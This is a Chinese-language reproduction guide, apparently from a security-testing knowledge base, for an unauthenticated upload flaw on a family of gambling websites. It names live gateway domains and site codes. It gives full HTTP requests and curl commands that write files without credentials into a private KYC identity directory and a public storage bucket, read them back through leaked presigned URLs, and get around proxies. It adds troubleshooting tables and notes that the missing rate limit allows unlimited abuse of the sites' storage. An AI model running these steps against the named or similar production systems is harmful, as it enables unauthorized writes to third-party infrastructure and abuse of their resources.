# 同族博彩站群 /hall/api/backstage/upload —— 零凭据按 Upload-Business-Id 分叉写生产 OSS（KYC_HIP 私有实名目录 + STS V4 预签名 / claim 公有桶）

## 一、适用面（同族通用，换 siteCode 即可复用）

同一 Go 微服务 handler 挂在同族多个白标站点的 `/hall/api` 网关上，缺陷与参数形态完全一致，只换 `siteCode` / `domain` / 桶域三处。

- 只打 **api_domain**（叶响应带 `x-env-go-biz-*`，如 `x-env-go-biz-backstage: 0`）。主站前端域直打 `/hall/api/*` 多为 SPA `404 / 310B` 假阴性。
- 该族域名对平台流量代理常 TLS 握手失败 → 必须 `curl -sk --noproxy '*'` 直连（或用 `urllib ProxyHandler({})` / `trust_env=False`）。
- 固定头族：`siteCode` / `currency` / `language` / `platformType` / `domain` / `x-data-mode`。
- **落点与读控制完全由请求头 `Upload-Business-Id` 决定**：

| Upload-Business-Id | 落盘目录 | 读控制 | 实测回显 |
|---|---|---|---|
| `KYC_HIP` | `<bucket>/siteadmin/private/kyc/hip/<随机md5>.<png\|jpg\|gif>` | **私有**（匿名 403） | 200 `code:1` + 3600s STS V4 预签名读 URL |
| `claim` | `<bucket>/claim/upload/<uid>_<ts>.png` | 公有匿名读 | 200 `code:1` + 直链，匿名 GET 200 |
| 其余 13 种（PAY / PAYQR / CERTIFY / KYC / FEEDBACK / AVATAR / CLUB，大小写各测） | — | — | 200 `{"errorCode":4112402,"code":402}`（未受理） |

实例矩阵（同一 handler、同一缺陷）：
| siteCode | 网关 | 前提 |
|---|---|---|
| **2530** | `*.a02.azurefd.net`（本例三网关同构） | **零凭据** |
| 2860 | js.pk177.win | 零凭据（预签名回读直证） |
| 1386 | a13g05s9.gbhhdjsym071508.cc | 零凭据 |
| 3723 | www0116svipsnakak.wasfs.vip | guest 会话（公开静态 token 换 getFastLogin） |

## 二、前置条件

1. **零账号、零 Cookie、零会话**：`token` 与 `x-object-id` 请求头**整字段不发送**。
   - 填随机假值不是"更零凭据"，会回 `410099 当前设备已被登出`（假阴性）。
2. 一张**能过服务端真实图片解析**的图片（本 handler 做真实解码 + 扩展名白名单，不是任意文件写）。本例 1502B 24×24 RGB PNG，`md5=fd7cc5639ac1a3b0023d395c1faf97f4`。**勿投真实证件/隐私素材**。
3. 桶域名模式：`<8hex>-<siteCode>-ppp.oss-accelerate.aliyuncs.com`；同 region 的 `oss-cn-hongkong.aliyuncs.com` 端点亦通。响应里的 `{$WG_BUCKET_SITE$}` 是**前端渲染占位符**，回读前必须自己替换成真实桶域。
4. 预签名 `x-oss-expires=3600`，**取得后须即时回读**，过期即 403。

## 三、复现步骤

### 步骤 0｜判门：证明 action 已挂载（排除网关统一伪造 200）

```http
POST /hall/api/backstage/upload HTTP/1.1
Host: <api_gateway>
Content-Type: application/json
siteCode: 2530
currency: CNY
language: zh-CN
platformType: 5
domain: <主站站点域>
x-data-mode: plain

{}
```
→ `HTTP 200 / ~90B`
```json
{"errorCode":4112402,"code":402,"msg":"操作失败，请联系客服","time":1794541621}
```
⇒ 叶已挂载，只是缺 `multipart` + 白名单 `Upload-Business-Id`。

**必须同时做阴性对照**，否则无法排除"前缀通配 200"：
- `POST /hall/api/backstage/customer/upload`（同前缀未注册 action）→ `404 / 9B "Not Found"`
- `POST /hall/api/common/upload`、`POST /hall/api/upload` → `404 / 36B {"error_msg":"404 Route Not Found"}`

### 步骤 1｜KYC_HIP 分支：零凭据写私有实名目录 + 取得 STS V4 预签名

```http
POST /hall/api/backstage/upload HTTP/1.1
Host: <api_gateway>
siteCode: 2530
currency: CNY
language: zh-CN
platformType: 5
domain: <主站站点域>
x-data-mode: plain
Image-Validation-Mode: loose
Upload-Business-Id: KYC_HIP
Content-Type: multipart/form-data; boundary=----artex2530kyc
（不发 token 头、不发 x-object-id 头、不发 Cookie）

------artex2530kyc
Content-Disposition: form-data; name="uploadfile"; filename="probe.png"
Content-Type: image/png

<合法 PNG 1502B>
------artex2530kyc--
```
→ `HTTP 200 / ~396B`
```json
{"code":1,"msg":"返回成功","time":1794541634,
 "data":{"url":"{$WG_BUCKET_SITE$}/siteadmin/private/kyc/hip/<随机md5>.png?x-oss-credential=<STS_AK_ID_REDACTED>%2F20261113%2Fcn-hongkong%2Foss%2Faliyun_v4_request&x-oss-date=20261113T034714Z&x-oss-expires=3600&x-oss-signature=<REDACTED>&x-oss-signature-version=OSS4-HMAC-SHA256"}}
```
关键点：
- `x-oss-credential` 里的 `<AccessKeyId>/<date>/<region>/oss/aliyun_v4_request` 直接泄露 **STS AccessKeyId 标识与签名 region**（本例 `cn-hongkong`）。密钥本身不出现在任何客户端可见面。
- 字段名必须精确为 `uploadfile`；`file` / `uploadFile` / `img` 全是假阴性。

等价 curl：
```bash
GW=https://<api_gateway>; SC=2530
H=(-H "siteCode: $SC" -H 'currency: CNY' -H 'language: zh-CN' -H 'platformType: 5' \
   -H 'domain: <主站站点域>' -H 'x-data-mode: plain')
curl -sk --noproxy '*' -X POST "$GW/hall/api/backstage/upload" "${H[@]}" \
     -H 'Image-Validation-Mode: loose' -H 'Upload-Business-Id: KYC_HIP' \
     -F 'uploadfile=@probe.png;type=image/png' -o up.json -D up.hdr
```

### 步骤 2｜落盘直证（预签名回读，字节级比对）

```bash
BUCKET=<8hex>-<siteCode>-ppp.oss-accelerate.aliyuncs.com
curl -sk --noproxy '*' "https://$BUCKET/siteadmin/private/kyc/hip/<随机md5>.png?x-oss-credential=...&x-oss-date=...&x-oss-expires=3600&x-oss-signature=...&x-oss-signature-version=OSS4-HMAC-SHA256" \
     -o obj_read.bin -D hdr_read.txt
md5sum obj_read.bin
```
判据：
- `HTTP/1.1 200`
- `Content-Type: image/png`
- `Content-Length` == 投递字节（1502）
- `Server: AliyunOSS`、`Content-Disposition: attachment`
- **`md5(obj_read.bin)` == 投递物 md5** ⇒ 文件确实以我方字节落盘

备用读通道：经站点前端域（Cloudflare worker 回源）带同一 query 也 `200 / 1502`。

### 步骤 3｜私有性对照（证明预签名是唯一公网读通道）

```bash
curl -sk --noproxy '*' "https://$BUCKET/siteadmin/private/kyc/hip/<同一key>.png"   # 去掉全部 x-oss-* 参数
```
→ `HTTP/1.1 403`
```xml
<Error><Code>AccessDenied</Code><Message>You do not have read permission on this object.</Message></Error>
```
交叉验证：OSS hongkong 端点同 key → 403 / `EC 0003-00000005`；AWS S3 镜像桶 `<8hex>-<siteCode>-ppp.s3.ap-east-1.amazonaws.com` 同 key → 403 AccessDenied；站点前端域同 key → 403（`cf-cache-status` 无命中）。
⇒ 该目录读控制确实生效，**预签名 URL 是唯一公网读通道**，排除"本来公有"。

### 步骤 4｜白名单分叉（排除通配伪造）

把 `Upload-Business-Id` 换为 `PAY` / `PAYQR` / `payqr` / `CERTIFY` / `certify` / `KYC` / `kyc` / `FEEDBACK` / `feedback` / `AVATAR` / `avatar` / `CLUB` / `club`（13 种，含大小写）：
→ 一律 `200 / ~108B` `{"errorCode":4112402,"code":402,"msg":"操作失败，请联系客服"}`
⇒ 受理由 biz-id **精确白名单**驱动，不是通配。`KYC_HIP` 是白名单内合法值。

### 步骤 5｜claim 分支（第二处零凭据写入面，公有读）

```
Upload-Business-Id: claim
Content-Type: multipart/form-data; boundary=----y
--y
Content-Disposition: form-data; name="uploadfile"; filename="probe.png"
Content-Type: image/png

<合法 PNG>
--y--
```
→ `HTTP 200 / ~153B`
```json
{"code":1,"data":{"url":"https://<bucket>/claim/upload/<uid>_<ts>.png"}}
```
匿名 GET 该链 → `200 / 1523`；经站点前端域亦 200。
⇒ 对象键 `uid_timestamp` 可预测，但与 KYC_HIP 不同，**写入的是公有桶目录**。

### 步骤 6｜多网关同构（三入口任一可用）

同一 siteCode 的多个 `*.a02.azurefd.net` 网关对 `KYC_HIP` 分支均 `200 / code:1`，各自回吐**不同随机 md5 名** ⇒ 同一后端、多入口，打点时先探活再选网关。

## 四、判据速查

| 观察 | 结论 |
|---|---|
| 200 + `{"code":1,...,"url":"...siteadmin/private/kyc/hip/..."}` | 零凭据受理 + 签发私有对象预签名 |
| 预签名回读 200 且 `md5==投递物` | 文件真实落盘（不止"看起来受理"） |
| 同 key 去签名 403 AccessDenied | 目录私有，预签名是唯一读通道 |
| 空 JSON → 200/90B `4112402` | action 已挂载，需 multipart+biz-id |
| 同前缀未注册 action → 404/9B | 非网关通配 200 |

## 五、已证否边界（勿夸大，写报告时如实标注）

| 尝试 | 结果 | 结论 |
|---|---|---|
| 用预签名 URL 的签名参数换 key 读别的对象 | 403 `SignatureDoesNotMatch`，`CanonicalRequest` 逐字回显 `/<bucket>/<key>` | SIGv4 绑定 key，**签名不可横向复用** |
| 复用 GET 签名改 method 发 PUT（同 key 或换 key） | 403 `SignatureDoesNotMatch` | 预签名**不是写入票据** |
| 桶根匿名 `PUT /<random>.png` | 403 `You have no right to access this object because of bucket acl`（S3 镜像同 403） | **桶级匿名写不成立**，写入只能经 handler |
| `GET /?list-type=2&max-keys=5`、`?prefix=` | 200 / ~154394B，返回站点 SPA index.html（桶开静态托管，非 XML 列举） | **桶列举不成立** |
| `GET /?acl` | 403 `<EC>0003-00000905</EC>` | ACL 不可读 |
| `filename` 注入 `../../cocos/x.png` / `/artex_t2.png` / `siteadmin/private/kyc/hip/x.png` | 落点不变，且同文件两次投递回**不同随机名** | **键不可控**，不能覆盖 `/cocos/config_data.json` 等站群静态件 |
| `x.pdf`（KYC 分支）/ `x.html` / `x.svg` / `x.txt`（claim 分支） | 416 / `{"errorCode":4112416,"code":416}` | 扩展名白名单 |
| HTML 内容伪装成 `.png` | 416 | 服务端**真实图片解析** ⇒ 不构成 text/html 托管、存储型 XSS、脚本驻留或 RCE |
| 连续 10 次零凭据上传 | 10/10 成功，5 秒内完成，无 429、无验证码、无配额提示 | **无频控**，可无限量向他人生产桶写入对象（存储/流量滥用） |
| 2000×2000 PNG（446019B） | 受理，落盘 414252B | 大文件可写 |
| 3000×3000 PNG（约 1.49MB） | 单发 60s 未返回，超时中止 | **未取得结论，不得断言** |

## 六、失败排查

| 现象 | 原因 / 处置 |
|---|---|
| `200` / 90~108B / `errorCode:4112402` + `code:402` | `Upload-Business-Id` 缺失或不在白名单 → 换 `KYC_HIP` |
| `41050 操作失败` / `41050 格式不符` | 载体错：必须真 `multipart/form-data` + boundary，字段名精确 `uploadfile`；内容必须能过真实图片解析 |
| `410099 当前设备已被登出` | `token` 头填了随机假值 → 本 handler 不认 token，**整字段删掉** |
| `404 / 9B` 且无 `x-env-*` 头 | action 名错，或该 siteCode 未挂载；先跑随机 action 基线排除"统一伪造 200" |
| `404 / 36B {"error_msg":"404 Route Not Found"}` | 打到了不存在的 `/hall/api/*` 前缀叶 |
| 回读 `403 AccessDenied` | 签名过期（`x-oss-expires=3600`，须即时回读）、桶域替换错，或漏把 `{$WG_BUCKET_SITE$}` 换掉 |
| 回读 `404 NoSuchKey` | `{$WG_BUCKET_SITE$}` 未替换成正确租户桶域 |
| 回读 `403 SignatureDoesNotMatch` | 签名被横向复用（换 key / 换 method） |
| `416` + `errorCode:4112416` | 扩展名不在白名单，或内容不是真实图片 |
| 代理下 TLS 000 / 握手失败 | 该族域名需 `--noproxy '*'` 直连 |

## 七、影响面（如实）

1. **未认证写入生产存储（私有实名目录）**：任何未登录的公网请求者可把任意"能过图片解析"的图片写入站点的 KYC 实名凭证私有目录 `siteadmin/private/kyc/hip/`。
2. **私有对象可达性交给请求方**：服务端直接把该私有对象的 3600s STS V4 预签名读 URL 回吐给匿名请求者，并暴露 STS AccessKeyId 标识与 region。
3. **公有托管面**：`claim` 分支写入公有桶并回吐匿名可读直链，可被用于第三方内容托管。
4. **资源滥用**：单 IP 连续上传无任何频控，可无限量消耗他人生产桶的存储与流量。
5. **不成立**：桶级匿名 PUT/列举均 403；签名绑定 key+method 不可横向复用；对象键服务端随机不可控；扩展名白名单 + 真图解析拒绝 html/svg ⇒ 不构成脚本驻留入口、输出编码缺陷或命令执行。

## 八、关联条目（避免重复造轮子）

- 同 handler 的 KYC_HIP 分支多租户实证：`hall-backstage-upload-guest-kyc-hip-presigned-sts-url`（siteCode 2860 零凭据+回读直证 / 3723 guest 会话 / 1386 零凭据）
- siteCode 1386 双零凭据上传写面：`hall-api-1386-uploadpay-backstage-zerocred-dual-write`
- 姊妹叶 `backstage/customer/uploadFile`（写 `feedback/upload/` 公有直链，**不同 action**）：`hall-backstage-customer-uploadfile-zerocred-feedback-oss-pub` / `hall-backstage-customer-uploadfile-zerocred-sitecode2530`
- claim 直链路径叶：`hall-backstage-upload-zerocred-claim-public-oss-write`

> 本条是 siteCode=2530 的 `/hall/api/backstage/upload` 独立 action 实例，与上述 customer/uploadFile 叶不是同一接口，不构成重复。